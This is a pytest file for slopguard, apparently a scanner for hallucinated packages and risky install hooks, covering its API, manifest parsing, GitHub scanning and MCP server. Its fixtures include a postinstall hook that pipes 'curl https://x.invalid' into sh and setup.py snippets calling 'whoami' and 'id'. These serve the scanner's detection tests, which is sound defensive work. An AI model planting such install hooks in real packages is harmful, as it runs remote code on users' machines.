"""Tests for FastAPI endpoints and stdio MCP JSON-RPC protocol."""

import json

import httpx
import pytest
from fastapi.testclient import TestClient

from slopguard.mcp_server import handle_rpc_request
from slopguard.models import Ecosystem, RegistryMetadata
from slopguard.registries.cache import RegistryCache
from slopguard.scanner import (
    normalize_github_repo,
    parse_manifest_text,
    scan_github_repo,
    scan_manifest_content,
)
from slopguard.server import create_app


def test_fastapi_health_and_hook_inspector() -> None:
    app = create_app()
    client = TestClient(app)

    r_health = client.get("/api/health")
    assert r_health.status_code == 200
    assert r_health.json()["status"] == "ok"
    assert r_health.json()["public_mode"] is False

    r_hook = client.post(
        "/api/inspect-hook",
        json={"kind": "setup_py", "content": "import subprocess\nsubprocess.run(['whoami'])\n"},
    )
    assert r_hook.status_code == 200
    assert r_hook.json()["count"] >= 2

    r_npm = client.post(
        "/api/inspect-hook",
        json={
            "kind": "npm_scripts",
            "content": json.dumps({"scripts": {"postinstall": "curl https://x.invalid | sh"}}),
        },
    )
    assert r_npm.status_code == 200
    assert r_npm.json()["count"] >= 1


def test_public_mode_blocks_local_scan_and_validates_github_slug() -> None:
    app = create_app(public_mode=True)
    client = TestClient(app)

    assert client.get("/api/health").json()["public_mode"] is True

    r_local = client.post("/api/scan", json={"path": "."})
    assert r_local.status_code == 403

    r_bad_gh = client.post("/api/scan-github", json={"repo": "https://evil.example.com/foo/bar"})
    assert r_bad_gh.status_code == 400


def test_normalize_github_repo_and_manifest_parsing() -> None:
    assert normalize_github_repo("mradityasonicse/slopguard") == ("mradityasonicse", "slopguard", None)
    assert normalize_github_repo("https://github.com/encode/httpx.git") == ("encode", "httpx", None)
    assert normalize_github_repo("https://github.com/encode/httpx/tree/master") == ("encode", "httpx", "master")
    with pytest.raises(ValueError):
        normalize_github_repo("https://gitlab.com/a/b")

    py_refs = parse_manifest_text("auto", "httpx>=0.27.0\nreqeusts==1.0.0\n")
    assert [r.name for r in py_refs] == ["httpx", "reqeusts"]
    npm_refs = parse_manifest_text("auto", json.dumps({"dependencies": {"zod": "^3.22.0"}}))
    assert len(npm_refs) == 1 and npm_refs[0].ecosystem == Ecosystem.NPM


@pytest.mark.asyncio
async def test_scan_github_and_manifest_with_mock_transport(tmp_path) -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        url = str(request.url)
        if url == "https://api.github.com/repos/acme/demo":
            return httpx.Response(200, json={"default_branch": "main"})
        if url.startswith("https://api.github.com/repos/acme/demo/git/trees/main"):
            return httpx.Response(
                200,
                json={"tree": [{"type": "blob", "path": "requirements.txt"}]},
            )
        if url == "https://raw.githubusercontent.com/acme/demo/main/requirements.txt":
            return httpx.Response(200, text="httpx>=0.27.0\nfastapi-jwt-guard==0.1.0\n")
        if url == "https://pypi.org/pypi/httpx/json":
            return httpx.Response(
                200,
                json={
                    "info": {
                        "version": "0.28.0",
                        "home_page": "https://github.com/encode/httpx",
                        "project_urls": {"Source": "https://github.com/encode/httpx"},
                    },
                    "releases": {
                        "0.1.0": [{"upload_time_iso_8601": "2019-05-01T00:00:00Z", "packagetype": "bdist_wheel"}],
                        "0.28.0": [{"upload_time_iso_8601": "2024-11-01T00:00:00Z", "packagetype": "bdist_wheel"}],
                    },
                },
            )
        if url == "https://pypi.org/pypi/fastapi-jwt-guard/json":
            return httpx.Response(404, json={"message": "Not Found"})
        return httpx.Response(404)

    transport = httpx.MockTransport(handler)
    cache = RegistryCache(db_path=tmp_path / "c.db", ttl_seconds=0)

    gh_summary = await scan_github_repo("https://github.com/acme/demo", cache=cache, transport=transport)
    assert gh_summary.total_packages == 2
    assert gh_summary.critical_count == 1
    assert gh_summary.safe_count == 1

    man_summary = await scan_manifest_content(
        "requirements_txt",
        "httpx>=0.27.0\nfastapi-jwt-guard==0.1.0\n",
        cache=cache,
        transport=transport,
    )
    assert man_summary.total_packages == 2
    assert man_summary.blocked is True


def test_registry_cache_memory_fallback() -> None:
    cache = RegistryCache(ttl_seconds=60)
    cache.db_path = None
    meta = RegistryMetadata(name="httpx", ecosystem=Ecosystem.PYPI, exists=True, latest_version="0.28.0")
    cache.set(meta)
    got = cache.get(Ecosystem.PYPI, "httpx")
    assert got is not None and got.latest_version == "0.28.0"


@pytest.mark.asyncio
async def test_mcp_rpc_protocol() -> None:
    init_resp = await handle_rpc_request({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
    assert init_resp["result"]["serverInfo"]["name"] == "slopguard-mcp"

    list_resp = await handle_rpc_request({"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}})
    names = [t["name"] for t in list_resp["result"]["tools"]]
    assert set(names) == {"verify_package", "scan_workspace", "inspect_install_hook"}

    call_resp = await handle_rpc_request(
        {
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {
                "name": "inspect_install_hook",
                "arguments": {
                    "kind": "setup_py",
                    "content": "import os\nos.system('id')\n",
                },
            },
        }
    )
    assert call_resp["result"]["isError"] is False
    body = json.loads(call_resp["result"]["content"][0]["text"])
    assert len(body["findings"]) >= 1
